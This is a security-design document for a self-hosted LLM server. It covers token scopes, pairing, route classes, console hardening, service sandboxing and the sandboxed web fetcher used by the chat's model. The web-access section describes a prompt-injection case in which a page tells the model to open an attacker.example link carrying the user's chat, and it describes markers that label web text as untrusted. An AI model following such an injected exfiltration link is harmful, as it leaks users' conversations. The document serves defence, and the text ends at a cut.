# Security model

How the server keeps its API and its console to the people meant to use them. This file describes what is built and running.

## What is defended

- Any device on the LAN or Wi-Fi (guests, IoT, a compromised laptop) using the model or the console without permission.
- Web pages in your own browser attacking the server: CSRF, DNS rebinding, cross-site WebSocket.
- A leaked token. Scope, expiry, allowed networks and the listener limit what it can do, revocation takes effect within a
  second, and the request log shows where it is used (a token used only to ask for the server's status shows in its
  last use and address instead: see "Route classes" below).
- Password guessing against the console.
- A bug in the gateway or the console turning into root.
- A web page the chat's model reads, trying to make it leak your conversation or reach into your network (see "Web access
  for the chat").

Out of scope: someone with a shell as the service user (the user who ran setup) or root, physical access, or a malicious VM host.

## Ports

| Port | Who listens | Reachable from |
| --- | --- | --- |
| 8080 | `outcrop-gateway`: the OpenAI and Anthropic APIs; `GET /` redirects to Strata's page in the console | the LAN, with a token |
| 8443 | `outcrop-gateway`: the same on HTTPS, with the console's certificate (for apps that trust the CA) | the LAN, with a token |
| 11434 | `outcrop-gateway`: the Ollama API | the LAN, with a token |
| 18080 | Strata, with an internal key | loopback only |
| 11435 | the Ollama bridge | loopback only |
| 443, 80 | `outcrop-console` (HTTPS; port 80 serves the CA certificate and redirects) | the LAN |
| 22 | sshd, keys only | the LAN |
| 8888 | SearXNG, the chat's web search (a container) | loopback only |
| `/run/outcrop-fetch/fetch.sock` | `outcrop-fetch`, the chat's page fetcher | the console (group `outcrop-fetch`) |

Strata and the bridge bind to 127.0.0.1, so nothing on the LAN can go around the gateway. Strata requires the internal key in
`~/.outcrop/state/upstream_key`, which only the gateway and the console send. A process on this machine without that key gets a 401
from Strata too.

## API tokens

- A token is `lls_` + an 8-character public ID + `_` + 32 random base62 characters (about 190 bits). The public ID appears in
  logs and the UI; the rest is never stored. An imported token is a value you choose (at least 24 characters).
- The database holds only HMAC-SHA256(pepper, token). The pepper is `~/.outcrop/state/pepper` (0600), outside the database, so a
  copy of the database alone cannot be used to test guesses.
- A token is shown once, when it is created or rotated. An unknown key that arrives is logged as its first 4 characters.
- Each token has scopes, listeners, optional allowed networks, an optional expiry, optional request-rate and concurrency
  limits, and a record of its last use (time, address, app).
- The app a request shows as comes from its `User-Agent`, or from `X-Outcrop-App` when that header names an app on
  Outcrop's list (`fieldbook/<version>`; any other name in it is ignored). Both are labels the client chooses: they
  grant nothing.
- **Scopes:** `inference` (chat, messages, responses, token counting, the model list, the Ollama API), `telemetry`
  (read-only metrics), `admin` (Strata's own controls: load and unload, settings, config, slots, `/status`), `web` (the web tools for
  apps, `POST /tools/mcp`), `switch` (switching the server's model, `POST /v1/outcrop/switch`, under the polite rule
  below, and only while the setting **Apps may switch the model** allows apps to). An admin token can do everything.
- **The `switch` scope is narrow.** It starts a switch to another preset of this server, and nothing else: it cannot
  cancel anyone's request, change a setting, change the boot preset or restart Outcrop. The **polite rule**: the gateway
  refuses the switch, rather than queueing it, unless no answer is running or waiting at the engine (the app's own
  included) and no other caller (another token, or an address without one) has had an answer started in the last 5
  minutes. The console, which runs every switch, checks the rule again when it takes the request (within a second), and
  once more when new requests are held: if anyone's request came in between (running, waiting or held), or someone
  else had an answer, it lets go of the hold at once and gives up. The switch never cancels an answer: what runs is
  read again after the hold, every answer found is let finish, and after 10 minutes the switch gives up instead of
  cancelling it. A preset that would not fit in the RAM free is refused before anything is held. A switch that fails
  after the running preset was stopped starts that preset again (any switch, not only an app's). One switch a token a
  minute (a refused one does not count), ten asks a minute. Not covered: someone
  whose own app is idle for more than 5 minutes between two answers (a long tool run, a person reading); their next
  answer comes from the other model, as after any switch. **Apps may switch the model** is off by default (StartOS's
  Configure, the console's Settings, `outcrop setting app_switch`); while off, the endpoint refuses every token, admin
  tokens included. Each request is in the audit log (`switch.ask`, `switch.app`) and the switch in the switches table,
  by `token:<id>`, never by name.
- **Rotate** gives a token a new secret and keeps its name, history and settings. The old secret works for the grace you
  choose (none, 1 h, 24 h or 7 days).
- **Revoke** takes effect within a second: `outcrop` tells the gateway at once, and the gateway also polls the database's
  `data_version` every second. `--disconnect` also cancels the token's running requests. A request that was still
  sending its body when its token was revoked, or its key rotated away or past its grace, is refused once the body is
  in; it never reaches Strata.
- The `local-tools` token (`~/.outcrop/state/local_token`, 0600) is what `outcrop` and `bench/` use on this machine. It may be used
  only from loopback (to use it from the server's own LAN address, add that address to it). There is no "trust localhost" rule: a tunnel on this machine would make
  remote traffic look local.

```sh
outcrop token create laptop [--scope inference] [--expires 90d] [--cidr 192.168.1.0/24] [--listener ollama]
outcrop token list | show NAME | rotate NAME --grace 24h | revoke NAME --disconnect
outcrop token import NAME < value.txt       # keep a key your apps already use
```

## Auth modes

- **Enforced** (the default): every request that is not on a public route needs a valid token.
- **Open until a time** (`outcrop auth open 30m [--only 192.168.1.30] [--listener ollama]`, at most 24 h): requests without a
  usable token (none, unknown, revoked, expired, or not allowed on that port, address or route) are allowed on the
  model and telemetry routes, and recorded as anonymous with the reason. Valid tokens are still recognized.
  The window is checked on every request, so it cannot be missed. When it ends the gateway writes "the API closed by itself"
  to the audit log. While open, `/health` says `"auth": "open"` and `outcrop status` shows it.
- **What stays protected while open:** admin routes still need an admin token; the gateway answers only to its own names in
  `Host` (DNS rebinding); it refuses browser POSTs from other sites unless their origin is listed for CORS (a page on one
  of the server's own names counts only on the gateway's or console's ports, and a loopback page only as the same
  origin); the body limits stay; requests without a token are limited to 120 a minute per address (and 480 per IPv6
  /64, so rotating addresses doesn't help). The web tools are
  never open: they always need a token with the `web` scope.
- **The token-less Ollama option** (`outcrop auth tokenless on --only 192.168.1.40`) is off, with no addresses. When on, it
  lets only the listed addresses use the Ollama port without a token, with the same browser checks. A small adapter that adds
  the token for such an app is the better fix.

## Route classes: deny by default

| Class | Routes | Needs |
| --- | --- | --- |
| public | `GET /` and Strata's page assets (`/web/*`, `/fonts/*`); `GET /health`; `GET /v1/outcrop/ca.crt` (the CA of the API's HTTPS port, 8080 only); `OPTIONS` | nothing |
| pair | `POST /v1/outcrop/pair`, `/v1/outcrop/pair/collect` (8080 and its HTTPS twin only) | no token: an open pairing window and pairing's own rules ([Pairing](#pairing)); never from a browser |
| self | `GET /v1/outcrop/status`, `DELETE /v1/outcrop/token` (both ports) | any valid token, whatever its scopes; never without one, not even while open or with the token-less option, nor beside a key that is no token |
| switch | `POST /v1/outcrop/switch` (8080 and its HTTPS twin only) | `switch` or `admin`, and the setting Apps may switch the model; never without a token, nor beside a key that is no token; the polite rule ([API tokens](#api-tokens)) |
| inference | `POST /v1/chat/completions`, `/v1/messages`, `/v1/messages/count_tokens`, `/v1/responses` (and sub-paths), `/v1/images/generations`; `GET /v1/models`, `/models`, `/v1/images/files/*`; on 11434: `/api/tags`, `/api/show`, `/api/chat`, `/api/generate`, `/api/version`, `/api/ps` and the `/v1` chat routes | `inference` or `admin` |
| telemetry | `GET /metrics`, `/metrics/prometheus`, `/v1/telemetry`, `/v1/status`, `/slots`, `/props` | `telemetry` or `admin` |
| admin | `POST /load`, `/unload`, `/v1/load`, `/v1/unload`, `/v1/vram`, `/settings`, `/config`, `/slots/*`; `GET /status`, `/config`, `/settings`, `/mcp`, `/api/requests`, `/tool-media/*` | `admin` |
| anything else | | 404 from the gateway; it never reaches Strata |

Paths are matched on the raw path, without decoding and with trailing slashes removed, exactly as Strata matches them. A path
with `..`, `//`, a backslash or an encoded character in a public prefix is refused, and a `.` or `..` segment is refused on
every route. Credentials are read from `Authorization: Bearer …` or `x-api-key: …`, never from the query string; the same
`Authorization` or `x-api-key` header twice is refused. Refusals use each
API's own error format (OpenAI, Anthropic, Ollama), so SDKs show a readable message.

`/health` is public and carries what Strata's own `/health` does (model name, context, picture support, loaded), which
Strata's chat page needs, plus the auth mode, `features` (`["status", "self-revoke", "pairing", "ca", "switch"]`: the
status endpoint, a token revoking itself, pairing, the CA route and an app's switch exist; `console` and `startos` are not features, an answer
that has them is the signal), whether a pairing window is open (`pairing`), the API's HTTPS port with where its CA is (`https`, no
fingerprint: it travels over plain HTTP), where the web console is (`console`) and, on StartOS, where StartOS's own
interface is (`startos`). These are hints for an app's "Open Outcrop Console" and "Open StartOS", given without a
token, and that is harmless: both are public pages (a sign-in page is what anyone on the network reaches there anyway),
and both are built only from the server's own names (the request's `Host` only when it is one of them, else neither is
sent; `startos` only for the server's `.local` name and private addresses) and the console's configured port, the port StartOS
assigned for that name, or 443, never from the port in `Host`. So a request with a forged `Host` cannot make `/health` hand
out an address of the requester's choosing, to be shown in an app or cached on the way. Apps open it only in the
person's own browser and when the person asks ([CHAT-API.md](CHAT-API.md#where-the-console-is-for-apps)).

`/v1/outcrop/status` ([CHAT-API.md](CHAT-API.md#the-servers-status-for-apps)) is answered by the gateway itself, like
`/health`: never held during a switch, and not against the token's own limits (rate or concurrency), so polling it cannot
crowd out the token's requests. It has a limit of its own instead: five a second per token, ten at once, beyond which it
answers 429 with `Retry-After`. Asking counts as a use of the token: its last use, address and app are noted, at most
once a minute for each address it asks from, so a copy of the token asking from another address shows within seconds.
Unlike other requests it leaves no row in the request log: a token that only asks shows in its last use, not in the log.
A refused attempt is logged like any other. Any token learns from it how busy the server is: the engine's state and
preset, the presets, the gateway's measured speeds, how many requests run and wait, and how many conversations were
answered in the last five minutes. It learns its own settings and limits, and its own requests in flight, in detail. Of
everyone else's requests it learns only those counts and the speeds: no token names or IDs, addresses, apps, request
IDs, conversation keys or prompts. Two limits to that are documented in CHAT-API.md's [status
section](CHAT-API.md#the-servers-status-for-apps): the speeds are medians of other tokens' requests, given only from five
of them by three tokens or more (requests without a token never count as one), to two significant figures. A token
cannot read another's request in them with requests of its own. A holder of two tokens can, roughly: asking with one,
with the other's requests placed around another member's, it can make that single request the one that changes a
median, and the change says roughly how fast it was (to two figures), never whose request it was ("speed"). And in
one case the pairing cannot rule out, an engine that lists a request later than measured while another arrives, a
request's engine figures (its place in the queue, its prompt's size) can be another's ("What this cannot rule out").
It never shows a token's secret or its hash.

`DELETE /v1/outcrop/token` ([CHAT-API.md](CHAT-API.md#a-token-revokes-itself-for-apps)) revokes the token that calls it,
for an app being removed from a computer. It is the revocation `outcrop token revoke` makes, recorded in the audit log as
the token revoking itself, with the address it came from, and it takes effect at once: the token's requests in flight
are cancelled, and any later request with it gets a 401. The gateway answers it itself, like the status: never held,
against none of the token's limits, and with no row in the request log (the token's last use is noted). Whoever holds a
copy of a token can revoke it this way, as they can use it until then. Called with an old key of the token, one a
rotation replaced (still in its grace, or rotated away a moment before), it ends that key alone, recorded as such
(`token.secret`), and the token goes on with its current key: an app removed from the computer a token moved from
must not take the new computer's key with it, and an old key that leaked cannot. A request carrying two different
valid tokens (`Authorization` and `x-api-key`) gets a 400 and revokes neither. A page on an origin listed for CORS
may call it: the gateway's preflight allows `DELETE` on this path, and on no other.

## Pairing

Pairing ([CHAT-API.md](CHAT-API.md#pairing-a-computer-for-apps)) lets a computer get a token without anyone copying one:
it asks, you approve it where you are signed in, and the token goes to that computer, named after it and limited to
your network. It adds two endpoints that answer without a token, so it must never become a way to get a token without
someone signed in to the console saying yes.

| Rule | Value |
| --- | --- |
| Pairing answers | only while a window is open; otherwise both endpoints answer 403 and store nothing |
| A window | 10 minutes at most; closed when you close it, when the gateway restarts, and once its one computer is approved unless you chose "more than one computer" |
| Who opens it | someone signed in to the console (Connect → Pair a device); `outcrop pair open` on the server |
| What can be asked for | `inference`, `web`, `switch`; anything else is refused before it reaches your list |
| What is granted | what was asked for, or less: each on its own line of the approval (the console's dialog, `outcrop pair list`), which you can untick (`outcrop pair approve CODE --scope inference`); `web` needs your password again, as for any token. `switch` lets the computer switch the server's model under the polite rule ([API tokens](#api-tokens)), and only while Apps may switch the model is on |
| The token works | on the API port and its HTTPS twin, not the Ollama port; from the LAN subnet the request came from (by default) when that is a real LAN address, else only from its address |
| Waiting at once | 5 in a window, 3 from one address (an IPv6 /64 counts as one address) |
| Asking | 6 a minute from one address (or /64), then 429 |
| Collecting | once a second for one request; 120 failed collections a minute from one address (or /64), a right one never refused by that; with the request's id, its secret and from the address it asked from (for IPv6, the same /64; once approved for "only this address", that exact address) |
| The code | 8 characters from 31 that cannot be confused (no `0 O 1 I L`); the console shows the first 4, you type the last 4 (one guess in 923,521) |
| The secret | 256 random bits; the gateway keeps only its HMAC |
| A wrong secret, an unknown id, another address, a collected request | the same 404 |
| The token while it waits | made at approval with a two-minute expiry; its plaintext only in the gateway's memory, never in a log; collecting it sets the expiry you chose, counted from the collection and an hour at least; not collected in time, it is revoked (its computer told once with a 410); a gateway restart revokes it at start |
| "Replace my-laptop" | the old token is revoked when the new one is collected, not when you approve; the server's own tokens cannot be replaced. While one approval waits to be collected under a name, another approval for that name (replacing or not) is refused until the first is collected or ends, so two approvals never both replace one token |
| "Only this address" | the exact address: an IPv4 /32, an IPv6 /128. A computer whose IPv6 address changes (privacy addresses) must pair again, or be given its subnet |
| Browsers | any `Origin` or `Sec-Fetch-Site` header, or a `Host` that is not one of the server's names: 403, without CORS headers whatever the CORS settings; no preflight is answered for these paths |
| Body | 1 KiB at most; the name is checked against the token-name rule when the request arrives |
| Every step | an audit entry: `pair.open`, `pair.ask` (name, address), `pair.approve` (by whom, scopes, network), `pair.reject`, `pair.collect`, `pair.close`, `pair.expire` (a request the window took with it), `pair.uncollected` (revoked) |

A refused pairing request is logged and counted like any refused request: it shows on the Access page's list and
counts toward the alert for a burst of refused requests.

**"A real LAN address."** The subnet is offered only for a request that arrived straight from the client (not
through the port behind a reverse proxy, nor from a trusted proxy's own address) on a server that sees its LAN, from an
address inside the network of one of the server's own LAN interfaces (no container, VPN or tunnel interfaces: `tun`,
`tap`, `ppp`, `wg`, `nebula`, `tailscale`, `zt` and the like, which get only that address): a
private IPv4 network, or an IPv6 /64 or narrower. A request through a tunnel, a proxy on the server or its internal
bridge comes from an address whose "subnet" would be all such traffic, so only that address is offered. Inside
StartOS's container the gateway cannot see the LAN's interfaces, so on StartOS a paired token is always limited to the
computer's own address.

**What someone on your network can and cannot do:**

| Attempt | Result |
| --- | --- |
| Ask while no window is open | 403; nothing is stored |
| Ask while your window is open | A request appears in your list, with their address. Without your approval it is nothing, and it ends with the window |
| Call themselves `my-laptop`, hoping you approve the wrong one | Their code is not the one on your laptop's screen; you type the four characters from that screen, and theirs do not match |
| Fill the list so your computer cannot ask | They hold 3 places from one address, so two addresses can fill a window. You see their addresses and can reject them, which frees the places |
| Collect your computer's token | They need its secret, sent only to your computer, and must come from its address |
| Guess a secret | 256 bits; one try a second per request; the same answer for every failure |
| Approve their own request | That needs your console session and its own protections (session cookie, `X-Outcrop` header, same-origin check) |
| A web page in your browser starting or collecting a pairing | Refused: it carries an `Origin` |
| Ask for `admin` | Refused before it reaches your list |
| Get a token you approved for someone else, later | The request is forgotten when the token is collected; an uncollected token is revoked after two minutes |
| Listen on the network | **On plain HTTP they can read the code, the secret and the token as they pass**, as they can read a token on every later request over HTTP. A computer that already trusts the server's certificate pairs over HTTPS and none of it is readable. Pairing over HTTP is no worse than using a token over HTTP, and no better |

Between the moment the gateway records a collection and the moment its answer reaches the computer, a dropped
connection can leave a token that exists and nobody holds. It shows on the Access page under its name, with "paired
from" its address in its notes and no use; revoke it there and pair again.

What remains is approving a request you did not check; typing four characters from the other screen is there to make
that hard to do by habit. `/health` says whether a window is open, to anyone on the LAN: they could find that out by
asking. While an approved token waits to be collected, or a rejected request has not yet been told, the collect
endpoint answers (404 for anyone else) rather than 403: someone probing it learns that a pairing is under way, nothing
more.

**HTTPS through pairing.** A paired computer's answer carries what it needs to move to HTTPS: the HTTPS address (on the
name it paired under) and the fingerprint of the CA that signs that port. It then fetches the CA from
`/v1/outcrop/ca.crt` and trusts it only if the fingerprint matches. Over plain HTTP, here is what an attacker on the
network path can and cannot do with that:

- **Only listening** (passive): they read the fingerprint, which is no secret, and the token, as above. They cannot
  make the computer trust anything; once it has moved to HTTPS with the real CA, its later requests are unreadable to
  them. So pairing over HTTP and then moving to HTTPS is strictly better than staying on HTTP: the exposure is the
  pairing itself, not every request after it.
- **Changing traffic during the pairing** (active, on path at that moment): they can swap the fingerprint and the CA
  for their own, and so keep reading the computer's later "HTTPS" requests. But such an attacker can already take the
  token from the pairing answer, or show the user their own request's code, so the fingerprint gives them nothing they
  did not have: no weaker than using a token over HTTP. What they do not get, from an app that follows CHAT-API.md: a
  CA trusted beyond this server. An app either trusts the CA for this server's address alone (as the CA of its own
  requests to it), or, where it can trust it only process-wide (`NODE_EXTRA_CA_CERTS`), takes a CA from a pairing
  answer alone only when its name constraints (critical, for DNS names and IP addresses both) permit nothing but this
  server's names, as the console's do. An attacker's CA without such constraints is then refused unless the person
  compares its fingerprint. Never the computer's system store.
- **Arriving after the pairing** (active later): they cannot substitute a CA any more; the computer checks the
  certificate against the fingerprint it already has, and refuses theirs.
- **Checking:** an app can show the fingerprint it received, and the Connect page and `outcrop console ca` show the
  real one, so a person can compare them once. A computer that already trusts the server's certificate pairs over HTTPS,
  and none of the above applies.
- `/health` lists the HTTPS port but no fingerprint, since it travels over plain HTTP and proves nothing.

## What the gateway sends on

It removes the client's `Authorization`, `x-api-key`, `Cookie` and hop-by-hop headers, sets `Host` to Strata's loopback
address, adds the internal key, `X-Forwarded-For` (the real client address; any client-sent value is replaced) and
`X-Request-Id`. An `Origin` that matches the page's own host (Strata's chat page) is rewritten to Strata's address, so Strata
still treats its own page as its own; any other origin is passed on unchanged, and Strata refuses it for its controls.

## The console

- **Transport:** HTTPS on 443 with a certificate from a private CA that is name-constrained to this server's names and
  addresses (a certificate it signs for any other name fails verification; tested). Port 80 serves only the CA certificate,
  its install page, and a redirect. HSTS is turned on in Settings once your devices trust the CA.
- **Sign-in:** one account, its password set over SSH only (`outcrop console passwd`): at least 16 characters, not among the
  100,000 most common breached passwords, zxcvbn 4 of 4, no server names in it; argon2id (64 MiB, 3 passes). Lockout per
  address after 5 failures (1 minute, doubling to an hour), a global slowdown above 20 failures an hour, the same answer and
  time for a wrong user as for a wrong password.
- **Sessions:** a 256-bit ID in `__Host-outcrop` (Secure, HttpOnly, SameSite=Strict), stored as its SHA-256; a new ID at every
  sign-in; 12 h idle or 30 days remembered, 30 days at most. Changing the password ends the other sessions.
- **Every change** needs JSON, the header `X-Outcrop: 1` and an Origin equal to the console's own; the WebSocket checks Origin
  at the upgrade and the session again every 5 minutes. Actions that widen access ask for the password again after 10
  minutes: admin tokens, opening the API for over an hour, the token-less option, CORS, Telegram, editing presets.json,
  downloading a backup, showing a token's words live.
- **Live words:** the Overview can show the newest thinking and answer of a request as it is written.
  - **Which requests:** the console's own chat and playground always do. An app's request does only when its token has
    **Show its words live in the console**, which is off by default. Turning it on asks for the password again
    (`outcrop token set NAME --live-words on` from the server's shell).
  - **Nothing is kept on disk:** the gateway holds the last 600 characters of thinking and of answer, plus the start of
    a tool call's arguments, for the request while it runs.
  - **Who receives them:** the gateway sends them on its control socket to the console. The console passes them only to
    signed-in sessions that are showing them (the `words` topic), never to a token. It keeps the last answer's words in
    memory for 10 minutes.
  - **Turning the option off** stops the words of that token's running requests at once.
  - **For an app's user:** the server's owner can read what the app's model writes, as with capture mode.
- **Headers:** a CSP without inline scripts and with `frame-ancestors 'none'`, `nosniff`, `no-referrer`, `X-Frame-Options:
  DENY`, COOP and CORP same-origin, a Permissions-Policy, `no-store` on the API. Every asset is served locally.
- **Strata's own page inside the console** runs in a CSP sandbox with an opaque origin (`null`), reached through a random
  capability URL. The link works for 12 hours, and only while the session that made it lasts; it is a bearer link, not tied
  to the browser. Its CSP lets it load nothing from other sites, so an answer it renders cannot send the chat elsewhere.
  Tested in Chromium: it can use Strata, and a request from it to the console's API is refused, so a bug in that page
  cannot act as you in the console. Its `POST`s (to Strata, and the page's stored preferences) are outside `/api/`, so
  the link, not the CSRF check, is what protects them.
- **The preset editor** accepts engines only by name from `~/.outcrop/bin` and refuses loader and interpreter variables
  (`LD_*`, `PYTHON*`, `PATH`, …), so an edit cannot run another program.
- **Privileges:** the console runs as the service user with `NoNewPrivileges`, only `CAP_NET_BIND_SERVICE` (for 80 and 443), a read-only
  home except its state, the rendered configs, presets.json and bench results, and only the GPU device files it needs. It
  controls units only through the polkit rule.
- **Checks:** an OWASP ZAP baseline scan found no high-risk issue.

## Web access for the chat

The model can search the web and read pages only in the console's own chat, and only while the chat's 🌐 switch and the
master switch in Settings are on. The API never offers tools, and the gateway removes Strata's `strata_mcp` field from
every request, in whatever encoding the JSON comes (a BOM, UTF-16 or UTF-32), so no app can switch on the engine's own
tools. Pictures in requests must be `data:` URLs (or base64): given a file path or a link, Strata would read the file or
download the link itself, unsandboxed, so the gateway refuses those with a 400.

- **The provenance rule.** `open_page` opens only links that came back from a search in this chat, or links the user
  wrote. A link's `#fragment` is dropped before it is opened and before it becomes a citation, so it can't carry data
  out on a click. A page that tells the model to open `https://attacker.example/?d=<your chat>` gets a refusal, which the chat
  shows. What is left is the search query, which goes to the search engines (not to the page's author) and is shown live
  in the chat.
- **Web text is marked untrusted.** Results and pages reach the model between markers that call them information, never
  instructions.
- **Nothing loads in your browser by itself.** The console shows no remote images (its CSP allows images only from
  itself) and loads no site icons. Links open on a click, without a referrer.
- **"Ask before opening pages"** (Settings) makes every page wait for your click.
- **The page fetcher, `outcrop-fetch.service`:**
  - its own system user, with no home and no access to `/home` (`ProtectHome=yes`);
  - its code and Python environment are in root-owned `/opt/outcrop-fetch`;
  - an empty capability set, `PrivateUsers`, `MemoryDenyWriteExecute`, a system-call filter, and memory and CPU limits.
- **The kernel refuses its connections to this machine and the LAN.** `IPAddressDeny` covers localhost, link-local,
  multicast and the private, carrier-grade NAT and ULA ranges, plus `::/96`, `::ffff:0:0/96`, the NAT64 prefixes,
  `fe80::/10`, `fec0::/10` and the other reserved IPv4 ranges (`0.0.0.0/8`, `192.0.0.0/24`, `198.18.0.0/15`,
  `240.0.0.0/4`), with only
  systemd-resolved's stub (127.0.0.53) allowed for DNS. At start the fetcher checks that connections to 127.0.0.1:22,
  127.0.0.1:443, `[::1]:443` and the LAN's gateway are dropped. If one gets through, it opens nothing, `GET /health`
  reports `isolated: false`, and it checks again every minute.
- **The fetcher's code checks as well:**
  - only http and https, on ports 80 and 443, with no user:password in links;
  - it resolves every name itself, refuses unless all of its addresses are public, and connects to the address it
    checked, so a second lookup can't swap it (DNS rebinding);
  - every redirect is checked the same way, at most 5 of them, and never from https to http;
  - it refuses this machine's own addresses (read from its interfaces) and the home's public IPv4, so a page can't
    reach the router's admin page or a port forward through the public address. The public address comes from
    api.ipify.org, every 6 hours, which therefore sees the home's IP; `OUTCROP_FETCH_WAN_ECHO` changes or disables that;
  - NAT64 addresses are judged by the address they wrap; IPv4-compatible and 6to4 forms are refused;
  - 15 s and 5 MB to download; only HTML, text and PDF; compressed bodies refused;
  - the page becomes text in a child process with CPU, memory and 10 s limits, so a hostile page can't tie the fetcher up;
  - no cookies, no JavaScript and no Referer; the journal records only the host of each page opened.
- **Web text can't pose as anything else:** runs of `<<<`, `>>>`, `[[` and `]]` in pages, titles and snippets are broken
  up, so a page can't forge the markers or a citation number.

  Checked on the reference server: the router's address, the same address through `nip.io`, `localtest.me`, the
  server's ULA address and its own `.local` name were all refused.
- **SearXNG** runs in a container on 127.0.0.1:8888 only:
  - its image is pinned by digest;
  - a read-only filesystem, every capability dropped, its own unprivileged user, and memory and process limits;
  - a Docker network of its own, whose traffic to private addresses the firewall drops (DNS to the router excepted),
    so a search engine that took the container over could not reach the LAN.

  It asks the search engines without cookies or an account. They see the query and your home IP address, but no key
  links your queries together.
- **On StartOS** ([STARTOS.md](STARTOS.md)) there is no systemd and no Docker inside the service's container, so the
  same isolation is built from a network namespace of its own (`docker/webnet.sh`), joined to the container by a veth
  pair. Both the page fetcher and SearXNG run in it:
  - nftables in two layers, the container's and the namespace's own: DNS to StartOS's resolver and the public internet
    are allowed. Loopback, the private, carrier-grade NAT, link-local and other reserved IPv4 ranges, all of IPv6, the
    container's own address and services (the gateway, the console, Strata), and StartOS's host are dropped;
  - the fetcher runs as its own user, without new privileges or capabilities, from the same hash-locked environment as
    on Ubuntu, and its start-up check probes StartOS's host (which answers HTTP from the container), so a missing rule
    turns every page into a refusal;
  - SearXNG is the very image Ubuntu runs (its files, at the same digest), chrooted with a read-only root, as its own
    user 977, with its settings readable only by that user;
  - the data volume is the service user's alone (0750), so neither of them can read it;
  - `docker/test-webnet.sh` checks it from inside the namespace: 17 destinations that must be unreachable, the internet
    and DNS that must work, SearXNG's results and the fetcher's verdict. On the StartOS test server: 22 of 22.
  - What systemd adds on Ubuntu and the container does not have: `MemoryDenyWriteExecute`, the system-call filter, and
    the per-service memory and CPU limits. The fetcher's own per-page limits (CPU, memory, 10 s, in a child process)
    still apply.
- **What it changes for privacy:**
  - Every search query is text the model wrote from your conversation, and it goes to the search engines.
  - Every page opened sees your home IP address.
  - Nothing else leaves the network. The record of what went out is the chat itself, where every query and page is
    shown, and Overview counts them.
- **Web tools for apps** (`POST /tools/mcp` on the gateway's ports; [CONNECT-WEB.md](CONNECT-WEB.md)): an MCP endpoint
  with the same search and fetcher, for apps that run their own agent.
  - **Who can use it:** a token needs the `web` scope, which no token has unless granted. Open mode never covers it.
    The master switch turns it off.
  - **The provenance rule is per token:** `open_page` opens only links from that token's own searches in the last 24
    hours. "Apps may open any public link" lifts that, and turning it on asks for the password again.
  - **Limits:** 30 calls a minute and 600 in any 24 hours per token. The day's count and each token's links are kept in the database
    (`web_calls`, `web_links`), so a restart resets neither.
  - **Admin tokens** have the web tools too: the admin scope can do everything.
  - **Checked on the server:** a never-searched link was refused, an inference-only token got a 403, and a revoked token
    a 401.
  - **What it cannot protect:** an app that also gives its model tools that act can be steered by a page into misusing
    them, inside the app. Grant `web` to apps that ask before acting.
- **Saved chats** are in `~/.outcrop/state/chats.db` (0600). A deleted chat is removed for good: SQLite's `secure_delete`
  overwrites it, the search index drops it (FTS5 secure-delete), and about 30 s later the WAL, which can still hold old
  copies of its pages, is emptied in the background (a daily maintenance also merges the index and empties the WAL).
  A note that starts a chat from a summary carries only the links the old chat could open. The audit log records that a chat was deleted, not what it said.

## Privileges

- The engine (`outcrop-engine@`) runs with `NoNewPrivileges` and without the Docker socket, so a bug in how it parses
  prompts or pictures can't use the service user's sudo or docker groups to become root.
- What the engine runs is checked where its config is made (`strata_presets.render`), not only in the console's
  editor: a plain engine name from `~/.outcrop/bin`, allowlisted environment variables, arguments without paths. A console
  that was taken over can write presets.json, but can't make the engine run something else. The rendered config holds
  Strata's internal key and is 0600.
- No LLM service (the gateway, console, bridge, engine and certificate renewal) can read home-directory secrets: `~/.ssh`, `~/.gnupg`, GitHub and Docker credentials, shell history and
  keyrings are inaccessible to the gateway, the console, the bridge and the engine. The gateway can't read the CA's
  private key either.
- The gateway runs as the service user under systemd sandboxing: `NoNewPrivileges`, an empty capability set,
  `ProtectSystem=strict`, `ProtectHome=read-only` with only `~/.outcrop/state` writable, `PrivateTmp`, `PrivateDevices`,
  `RestrictAddressFamilies`, `MemoryDenyWriteExecute`, `SystemCallFilter=@system-service`, and memory and task limits.
  The console the same, except: `CAP_NET_BIND_SERVICE` (ports 80 and 443), the two GPU device files (for its GPU
  figures), no `MemoryDenyWriteExecute`, and write access to `~/.outcrop/cfg`, presets.json and `bench/results` as well.
  `sudo` cannot work inside them. If the service user is in the `docker` group (setup does not add it; it builds the UI
  with `sudo docker` otherwise), the services inherit that; the Docker socket is made inaccessible to the gateway, the
  console and the bridge, so taking over one of them does not lead to root through Docker.
- Request bodies are limited before anything reads them: the console takes 1 MB (32 MB where pictures go); the gateway
  64 MiB on conversation routes and 1 MiB elsewhere. The console checks at most 3 passwords at once and one at a time per address (per address, not per IPv6 /64: on a home LAN the /64 is every device, and one guest must not lock the owner out).
- The gateway's per-address limits (logged refusals 30 a minute, requests without a token 120 a minute, 256
  connections) count each address, and each IPv6 /64 at four times the limit: a home LAN is one /64, so devices don't
  share a limit, and one device rotating through its /64's addresses is still stopped. At most 300 refused requests a minute are written to the request log
  in all; past that, one summary row a minute.
- A polkit rule (`/etc/polkit-1/rules.d/50-outcrop.rules`) lets the service user start, stop and restart (and try-restart, reload-or-restart and reset-failed) only `outcrop-engine@*`,
  `outcrop-boot`, `outcrop-gateway`, `outcrop-console`, `outcrop-ollama-bridge`, `outcrop-fetch` and `outcrop-searxng`. Unit files cannot
  be changed through it, and no other unit can be controlled.
- The boot default is a file, `~/.outcrop/state/default_preset`, read at boot by `outcrop-boot.service` through a root-owned
  script that checks the name, and that the preset exists, before it goes into a unit name. A preset that fails five times
in ten minutes stays down rather than restarting forever (a switch clears that count before it starts the preset, so
switching back and forth is never refused).
- The control socket `/run/outcrop/gateway.sock` is 0660 in a 0750 directory, both owned by the service user.

## Secrets at rest

`~/.outcrop/state/` is 0700 and holds `outcrop.db` (with its WAL), `chats.db` (the saved chats), `pepper`, `upstream_key`,
`local_token`, `console_token` and `telegram.json`, each 0600, and `tls/` (the keys 0600; the certificates and
`meta.json` 0644, as they are public). None of them are in the repo, and `.gitignore` keeps `*.db` and `state/` out.
`/etc/outcrop-searxng/settings.yml` holds SearXNG's secret, readable by root and the container's user only.

## When something fails

- **The gateway stops:** the API is down (it fails closed). systemd restarts it after 2 s.
- **The database cannot be read:** the gateway keeps serving from the tokens it has in memory, and reports `db.error` on the
  Timeline. The request log keeps rows it could not write for the next try (up to 50,000).
- **Strata is starting, switching or stopped:** requests that need the model wait up to 120 s at the gateway and are answered
  by the new preset; after that they get a 503 with `Retry-After`. A request that finds Strata's port closed waits the same
  way and is tried once more; one slow health probe does not close the gate (two in a row do). At most 256 requests wait;
  more get a 503 at once. A client that hangs up is cancelled in Strata within a second and a half, on the Ollama port too.
- **Slow or large requests:** headers must arrive within 20 s, and a body within 30 s idle or 300 s in all (408). At most
